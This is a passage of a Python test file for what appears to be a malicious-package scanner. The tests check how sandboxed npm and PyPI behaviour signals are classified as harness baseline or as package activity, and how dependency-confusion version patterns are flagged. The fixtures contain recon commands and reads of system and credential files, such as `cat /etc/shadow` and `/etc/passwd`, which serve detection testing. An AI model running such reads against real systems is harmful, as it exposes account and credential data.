        _sast("obfuscated-identifiers", "runtime", "evasion"),
        _sast("reads-env-vars", "runtime", "context"),
    ]
    report = _report("suspicious", sast, _harness_run())
    assert review_queue_reasons(report) == ["evasion"]
    assert review_priority(report) == "normal"


def _entrypoint_recon(*, owner: str | None, ppid: int = 1) -> list[SignalEnvelope]:
    """`id`, `uname -a`, `cat /etc/hosts`: entrypoint.sh's own first execs (request evidence)."""

    return [
        _signal(
            "dast.npm.process.execve",
            {"pid": pid, "ppid": ppid, "argv": argv},
            owner=owner,
        )
        for pid, argv in ((31, ["id"]), (32, ["uname", "-a"]), (33, ["cat", "/etc/hosts"]))
    ]


def test_the_entrypoints_own_recon_commands_are_the_sandbox_not_the_package() -> None:
    """The extractor files only the entrypoint's leading `id`/`uname -a`/`cat /etc/hosts`
    under the harness; those are baseline, and so is what they open."""

    from hyena_contracts.observations import (
        harness_pids,
        is_sandbox_baseline,
        review_priority,
    )

    recon = _entrypoint_recon(owner="harness")
    reads = [
        _signal("dast.npm.gvisor_strace.open_attempt", {"pid": 33, "path": "/etc/hosts"}),
        _signal("dast.npm.gvisor_strace.open_attempt", {"pid": 31, "path": "/etc/passwd"}),
    ]
    pids = harness_pids([*recon, *reads])
    assert {31, 32, 33} <= pids
    assert all(is_sandbox_baseline(signal, pids) for signal in (*recon, *reads))
    assert all(is_sandbox_baseline(signal, set()) for signal in recon)
    assert package_dast_observations(_bundle(*_harness_run(), *recon, *reads)) == []
    report = _report(
        "suspicious",
        [_sast("reads-env-vars", "runtime", "context")],
        [*_harness_run(), *recon, *reads],
    )
    assert review_priority(report) == "low"


@pytest.mark.parametrize("owner", ["package", "unknown", "dependency", None])
def test_the_same_recon_commands_run_by_anyone_else_stay_the_packages(owner) -> None:
    """A re-parented daemon runs `id` from PID 1 too; only the extractor's `harness`
    verdict (leading execs of the entrypoint) clears the command, never its name."""

    from hyena_contracts.observations import is_sandbox_baseline, review_priority

    recon = _entrypoint_recon(owner=owner)
    assert not any(is_sandbox_baseline(signal, set()) for signal in recon)
    queued = review_priority(_report("suspicious", [], [*_harness_run(), *recon]))
    # A dependency's commands are the dependency's, which the review queue never counted.
    assert queued == ("low" if owner == "dependency" else "normal")


def test_a_harness_owned_exec_with_other_arguments_is_not_the_recon_exemption() -> None:
    from hyena_contracts.observations import is_sandbox_baseline

    for argv in (["id", "-u"], ["cat", "/etc/shadow"], ["uname"], ["cat", "/etc/hosts", "/x"]):
        signal = _signal(
            "dast.npm.process.execve", {"pid": 31, "ppid": 3, "argv": argv}, owner="harness"
        )
        assert not is_sandbox_baseline(signal, set())


def _pypi_signal(owner: str | None, signal_type: str = "dast.pypi.file.file.write_outside_site"):
    data: dict[str, Any] = {"path": "/tmp/pip-build/x.py"}
    if owner is not None:
        data["owner"] = owner
    signal = _signal(signal_type, {"type": signal_type, "data": data})
    signal.payload["ecosystem"] = "pypi"
    return signal


@pytest.mark.parametrize(
    ("owner", "queued"),
    [
        ("build_tool", False),
        ("harness", False),
        ("package", True),
        # An actor the runtime could not place may be the package.
        ("unknown", True),
        (None, True),
    ],
)
def test_pypi_build_tool_records_do_not_queue_but_an_unplaced_actor_does(owner, queued) -> None:
    """PyPI keeps its owner in the wrapped event (`detail.data.owner`), not at the top of
    the payload as npm does."""

    from hyena_contracts.observations import review_priority, review_queue_reasons

    report = _report("suspicious", [], [_pypi_signal(owner)])
    assert bool(review_queue_reasons(report)) is queued
    assert review_priority(report) == ("normal" if queued else "low")


@pytest.mark.parametrize(
    ("name", "version", "expected"),
    [
        # An unscoped name and a version in the 99..999 band: a dependency-confusion upload.
        ("lib-internal", "99.10.9", "normal"),
        ("lib-internal", "200.0.3", "normal"),
        # Scoped, outside the band or a preview/date build: ordinary.
        ("@scope-m/api", "99.10.9", None),
        ("@pnpm/exe", "1100.0.1", None),
        ("lib-internal", "20261006.1738.54", None),
        ("lib-internal", "71.0.30-preview", None),
    ],
)
def test_the_version_shape_needs_an_unscoped_name_and_the_band(name, version, expected) -> None:
    from hyena_contracts.observations import review_priority

    report = _report(
        "insufficient_evidence",
        [_sast("manifest-version-outlier", "manifest", "context")],
        _harness_run(),
        name=name,
        version=version,
    )
    assert review_priority(report) == expected
